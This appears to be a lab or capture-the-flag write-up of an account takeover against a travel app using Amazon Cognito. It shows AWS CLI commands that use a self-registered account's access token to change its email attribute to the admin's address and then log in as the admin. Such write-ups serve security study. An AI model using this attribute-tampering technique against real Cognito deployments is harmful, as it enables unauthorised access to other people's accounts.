### Objective

Incognito Travel is rolling out a new authentication process for their flagship travel application. Before deploying to production, they have contracted Hack Smarter to rigorously test the new authentication flow. The target application leverages Amazon Cognito to handle its identity and access management.

Can you take over the admin's account?
### Take Action

Create an account with credentials `testHack@gmail.com:qwertyuiop`

![](Screenshot%202026-12-09%20at%2021.35.31.png)

When I scrolled down, I saw this user with `cory@hacksmart.hsm`, it might be useful information

![](Screenshot%202026-12-09%20at%2021.38.22.png)

View page-source you guys can see that the userPoolId and clientId are visible

![](Screenshot%202026-12-09%20at%2021.44.28.png)

![](Screenshot%202026-12-09%20at%2021.47.29.png)

We save the `TOKEN` in a variable in our terminal to use it to query for the `cognito-idp` using AWS CLI

```sh
export TOKEN=<TOKEN>

aws cognito-idp get-user --region us-east-1 --access-token $TOKEN
```

![](Screenshot%202026-12-09%20at%2021.49.27.png)

Next, I gonna update email to victim's email 

```sh
aws cognito-idp update-user-attributes \
--region us-east-1 \
--access-token $TOKEN \
--user-attributes Name=email,Value=Cory@hacksmarter.hsm
```

![](Screenshot%202026-12-09%20at%2021.50.45.png)

Next, we verify the change

```sh
aws cognito-idp get-user --region us-east-1 --access-token $TOKEN
```

![](Screenshot%202026-12-09%20at%2021.57.43.png)

After we've configured the user's email of our newly created account, we'll try to log in agina as `cory@hacksmarter.hsm` using our credential pair:

```
Cory@hacksmarter.hsm:qwertyuiop
```

![](Screenshot%202026-12-09%20at%2022.00.45.png)